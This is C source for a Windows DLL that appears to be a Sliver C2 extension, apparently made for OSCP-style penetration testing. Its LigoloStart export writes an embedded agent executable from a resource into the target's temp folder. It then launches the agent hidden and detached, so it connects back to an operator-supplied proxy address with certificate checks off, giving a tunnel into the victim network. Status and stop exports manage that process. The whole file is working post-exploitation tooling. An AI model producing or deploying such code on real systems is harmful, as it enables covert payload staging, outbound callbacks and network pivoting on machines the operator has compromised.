#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <wchar.h>

typedef int (__stdcall *sliver_output)(char *, int);
static HMODULE self_module;

BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) self_module = instance;
    return TRUE;
}

static int reply(sliver_output cb, const char *message) {
    if (cb && message) cb((char *)message, (int)lstrlenA(message));
    return 0;
}

static int agent_path(wchar_t *path, size_t capacity) {
    DWORD size = GetTempPathW((DWORD)capacity, path);
    if (!size || size >= capacity) return 0;
    const wchar_t *name = L"oscp-sliver-ligolo-agent.exe";
    if (wcslen(path) + wcslen(name) + 1 > capacity) return 0;
    wcscat(path, name);
    return 1;
}

static DWORD find_agent(const wchar_t *path) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W entry = {0};
    entry.dwSize = sizeof(entry);
    DWORD pid = 0;
    if (Process32FirstW(snapshot, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, L"oscp-sliver-ligolo-agent.exe") != 0) continue;
            HANDLE process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, entry.th32ProcessID);
            if (!process) continue;
            wchar_t image[MAX_PATH * 2];
            DWORD length = sizeof(image) / sizeof(image[0]);
            if (QueryFullProcessImageNameW(process, 0, image, &length) && _wcsicmp(image, path) == 0) {
                pid = entry.th32ProcessID;
                CloseHandle(process);
                break;
            }
            CloseHandle(process);
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
    return pid;
}

static int stage_agent(const wchar_t *path, sliver_output cb) {
    HRSRC resource = FindResourceW(self_module, MAKEINTRESOURCEW(1), MAKEINTRESOURCEW(10));
    if (!resource) return reply(cb, "ERROR: embedded agent resource missing\n");
    DWORD length = SizeofResource(self_module, resource);
    HGLOBAL loaded = LoadResource(self_module, resource);
    const void *bytes = loaded ? LockResource(loaded) : NULL;
    if (!bytes || !length) return reply(cb, "ERROR: embedded agent resource is empty\n");

    HANDLE existing = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_DELETE,
                                  NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (existing != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER size;
        int same = GetFileSizeEx(existing, &size) && size.QuadPart == length;
        CloseHandle(existing);
        if (same) return 1;
    }
    HANDLE file = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return reply(cb, "ERROR: cannot write agent to target temp directory\n");
    DWORD written = 0;
    BOOL ok = WriteFile(file, bytes, length, &written, NULL);
    CloseHandle(file);
    if (!ok || written != length) {
        DeleteFileW(path);
        return reply(cb, "ERROR: incomplete agent file write\n");
    }
    return 1;
}

__declspec(dllexport) int __stdcall LigoloStart(char *args, uint32_t size, sliver_output cb) {
    char callback[256] = {0};
    if (!args || size == 0 || size >= sizeof(callback)) return reply(cb, "ERROR: supply PROXY_IP:PORT\n");
    memcpy(callback, args, size);
    for (uint32_t i = 0; i < size; i++) {
        char c = callback[i];
        if (!((c >= '0' && c <= '9') || c == '.' || c == ':' || c == '[' || c == ']' ||
              (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || c == '-'))
            return reply(cb, "ERROR: invalid callback address\n");
    }
    if (!strchr(callback, ':')) return reply(cb, "ERROR: callback needs a port\n");

    wchar_t path[MAX_PATH * 2];
    if (!agent_path(path, sizeof(path) / sizeof(path[0]))) return reply(cb, "ERROR: temp path unavailable\n");
    DWORD prior = find_agent(path);
    char output[400];
    if (prior) {
        snprintf(output, sizeof(output), "ALREADY_RUNNING pid=%lu\n", (unsigned long)prior);
        return reply(cb, output);
    }
    if (!stage_agent(path, cb)) return 0;

    wchar_t wide_callback[256];
    if (!MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, callback, -1, wide_callback, 256))
        return reply(cb, "ERROR: callback encoding invalid\n");
    wchar_t command[2048];
    if (swprintf(command, sizeof(command) / sizeof(command[0]),
                 L"\"%ls\" -connect %ls -ignore-cert -retry -reconnect-timeout 3600", path, wide_callback) < 0)
        return reply(cb, "ERROR: command too long\n");
    STARTUPINFOW startup = {0};
    PROCESS_INFORMATION process = {0};
    startup.cb = sizeof(startup);
    BOOL ok = CreateProcessW(path, command, NULL, NULL, FALSE,
                             CREATE_NO_WINDOW | DETACHED_PROCESS, NULL, NULL, &startup, &process);
    if (!ok) {
        snprintf(output, sizeof(output), "ERROR: CreateProcess failed code=%lu\n", (unsigned long)GetLastError());
        return reply(cb, output);
    }
    snprintf(output, sizeof(output), "STARTED pid=%lu callback=%s path=%%TEMP%%\\oscp-sliver-ligolo-agent.exe\n",
             (unsigned long)process.dwProcessId, callback);
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    return reply(cb, output);
}

__declspec(dllexport) int __stdcall LigoloStatus(char *args, uint32_t size, sliver_output cb) {
    (void)args; (void)size;
    wchar_t path[MAX_PATH * 2];
    if (!agent_path(path, sizeof(path) / sizeof(path[0]))) return reply(cb, "ERROR: temp path unavailable\n");
    DWORD pid = find_agent(path);
    if (!pid) return reply(cb, "STOPPED\n");
    char output[80];
    snprintf(output, sizeof(output), "RUNNING pid=%lu\n", (unsigned long)pid);
    return reply(cb, output);
}

__declspec(dllexport) int __stdcall LigoloStop(char *args, uint32_t size, sliver_output cb) {
    (void)args; (void)size;
    wchar_t path[MAX_PATH * 2];
    if (!agent_path(path, sizeof(path) / sizeof(path[0]))) return reply(cb, "ERROR: temp path unavailable\n");
    DWORD pid = find_agent(path);
    if (!pid) return reply(cb, "ALREADY_STOPPED\n");
    HANDLE process = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
    if (!process) return reply(cb, "ERROR: cannot open agent process\n");
    if (!TerminateProcess(process, 0)) {
        CloseHandle(process);
        return reply(cb, "ERROR: cannot stop agent process\n");
    }
    WaitForSingleObject(process, 3000);
    CloseHandle(process);
    char output[80];
    snprintf(output, sizeof(output), "STOPPED pid=%lu\n", (unsigned long)pid);
    return reply(cb, output);
}
